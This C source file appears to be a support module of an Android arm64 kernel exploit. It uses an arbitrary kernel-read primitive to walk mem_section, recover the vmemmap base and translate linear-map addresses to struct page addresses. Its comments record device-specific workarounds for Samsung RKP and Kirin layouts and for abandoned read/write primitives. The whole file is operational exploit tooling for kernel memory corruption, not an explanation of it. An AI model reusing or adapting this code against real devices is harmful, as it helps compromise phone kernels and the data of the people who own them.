/*
 * vmemmap — sparsemem / vmemmap / struct-page address support.
 * Layer: support.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 * (The former pipe phys-r/w route was removed: unusable on WLZ.)
 */
#include "common.h"

/* memstart_addr as read from the live kernel.  arm64's linear map is
 *   v = PAGE_OFFSET + (phys - memstart_addr)
 * so pfn = (v - PAGE_OFFSET + memstart_addr) >> PAGE_SHIFT.  QEMU/Samsung
 * kernels usually keep memstart at 0, but on Kirin/Huawei it is e.g.
 * 0x80000000, and dropping it shifts every struct page by 32 MiB — the
 * "slab_cache reads 0" failure.  (b0q masked this by also having
 * VMEMMAP_START 32 MiB too high; the two errors cancelled.) */
uintptr_t phys_memstart;
/* Resolved from mem_section[] at runtime (see resolve_vmemmap_base); 0 means
 * "not known yet" and the compile-time VMEMMAP_START is used as a guess. */
uintptr_t vmemmap_runtime;
uintptr_t phys_max_pfn;

/* Section geometry, solved at runtime from two adjacent present sections. */
static uintptr_t vmemmap_pages_per_section;

#define WLZ_SECTION_PRESENT  (1ULL << 0)
#define WLZ_SECTION_HAS_MAP  (1ULL << 1)
#define WLZ_SECTION_MAP_MASK (~0xFULL)

static int wlz_section_entry(int fd, uintptr_t pfn, uint64_t *out) {
  uintptr_t arr = data_addr(MEM_SECTION);
  uintptr_t nr = pfn / vmemmap_pages_per_section;
  uintptr_t root = nr / 256;
  uintptr_t off = nr % 256;
  uint64_t chunk = kernel_read64(fd, arr + root * 8);
  if (chunk < DIRECT_MAP_BASE || chunk >= 0xffffffc000000000ULL) {
    return 0;
  }
  *out = kernel_read64(fd, chunk + off * 16);
  return 1;
}

/* Is this linear-map address backed by a present mem_section and below
 * max_pfn?  That is the fault-free replacement for a page-table probe (the
 * kernel page tables are relocated by RKP and cannot be walked here). */
int wlz_va_page_ok(int fd, uintptr_t va) {
  if (va < DIRECT_MAP_BASE || va >= 0xffffffc000000000ULL) {
    return 0;
  }
  if (!vmemmap_pages_per_section || !phys_max_pfn) {
    return 0;
  }
  uintptr_t pfn = (va - DIRECT_MAP_BASE + phys_memstart) >> PAGE_SHIFT;
  if (pfn >= phys_max_pfn) {
    return 0;
  }
  uint64_t coded = 0;
  if (!wlz_section_entry(fd, pfn, &coded)) {
    return 0;
  }
  return (coded & (WLZ_SECTION_PRESENT | WLZ_SECTION_HAS_MAP)) ==
         (WLZ_SECTION_PRESENT | WLZ_SECTION_HAS_MAP);
}

int resolve_vmemmap_base(int fd) {
  uintptr_t arr = data_addr(MEM_SECTION);
  pr_info("vmemmap: mem_section arr=%016zx\n", arr);
  phys_max_pfn = (uintptr_t)kernel_read64(fd, data_addr(MAX_PFN));
  pr_info("vmemmap: max_pfn=%016zx\n", phys_max_pfn);
  if (!phys_max_pfn || phys_max_pfn > (1UL << 30)) {
    return 0;
  }

  /* NB: a constant-VMEMMAP_START shortcut was tried and REVERTED: reading
   * struct page / vmemmap through the configfs primitive faults on WLZ
   * (pstore oops in __arch_copy_to_user), so the (removed) pipe phys-r/w
   * gate could not validate pages here.  Keep the mem_section walk (fails
   * gracefully). */
  long s_a = -1, s_b = -1;
  uint64_t coded_a = 0, coded_b = 0;
  for (int idx = 0; idx < 16 && s_b < 0; idx++) {
    uint64_t chunk = kernel_read64(fd, arr + idx * 8);
    if (!chunk) {
      continue;
    }
    pr_info("vmemmap: root[%d]=%016llx\n", idx, (unsigned long long)chunk);
    /* a chunk is a page-aligned kmalloc allocation inside the linear map.
     * NB: relaxing this to 8B accepted a NON-section chunk on WLZ -> bogus
     * vmemmap base -> calibration read faulted (pstore oops); keep strict. */
    if (chunk < DIRECT_MAP_BASE || chunk >= 0xffffffc000000000ULL ||
        (chunk & 0xfff) != 0) {
      pr_warning("vmemmap: root[%d] not a page ptr, skipping\n", idx);
      continue;
    }
    for (int off = 0; off < 256; off++) {
      uint64_t coded = kernel_read64(fd, chunk + off * 16);
      if ((coded & WLZ_SECTION_PRESENT) == 0) {
        continue;
      }
      coded &= WLZ_SECTION_MAP_MASK;
      if (!coded) {
        continue;
      }
      long nr = (long)idx * 256 + off;
      pr_info("vmemmap: section %ld coded=%016llx\n", nr,
              (unsigned long long)coded);
      if (s_a < 0) {
        s_a = nr;
        coded_a = coded;
      } else if (nr != s_a) {
        s_b = nr;
        coded_b = coded;
        break;
      }
    }
  }
  if (s_a < 0 || s_b < 0) {
    pr_warning("vmemmap: need two present sections (got %ld/%ld)\n", s_a, s_b);
    return 0;
  }
  int64_t diff = (int64_t)coded_a - (int64_t)coded_b;
  int64_t per_sect = diff / (int64_t)(s_b - s_a) / 64;
  if (per_sect <= 0 || (per_sect & (per_sect - 1)) != 0) {
    pr_warning("vmemmap: bad geometry diff=%llx a=%ld b=%ld ps=%lld\n",
               (unsigned long long)diff, s_a, s_b, (long long)per_sect);
    return 0;
  }
  vmemmap_pages_per_section = (uintptr_t)per_sect;
  vmemmap_runtime = (uintptr_t)(coded_a + (uint64_t)s_a * per_sect * 64);
  pr_info("vmemmap: sect %ld/%ld ps=%#zx base=%016zx\n", s_a, s_b,
          vmemmap_pages_per_section, vmemmap_runtime);
  return 1;
}

uintptr_t direct_to_page(uintptr_t addr) {
  uintptr_t pfn =
    (addr - DIRECT_MAP_BASE + phys_memstart) >> PAGE_SHIFT;
  return (vmemmap_runtime ? vmemmap_runtime : VMEMMAP_START) +
         pfn * STRUCT_PAGE_SIZE;
}

uintptr_t direct_to_head_page(int fd, uintptr_t addr) {
  uintptr_t page = direct_to_page(addr);
  uintptr_t head_addr = page + STRUCT_PAGE_COMPOUND_HEAD_OFF;
  uint64_t compound_head = kernel_read64(fd, head_addr);
  if (compound_head & 1) {
    return compound_head & ~1ULL;
  }
  return page;
}

uintptr_t page_to_direct(uintptr_t page) {
  uintptr_t base = vmemmap_runtime ? vmemmap_runtime : VMEMMAP_START;
  uintptr_t pfn = (page - base) / STRUCT_PAGE_SIZE;
  return DIRECT_MAP_BASE + (pfn << PAGE_SHIFT) - phys_memstart;
}
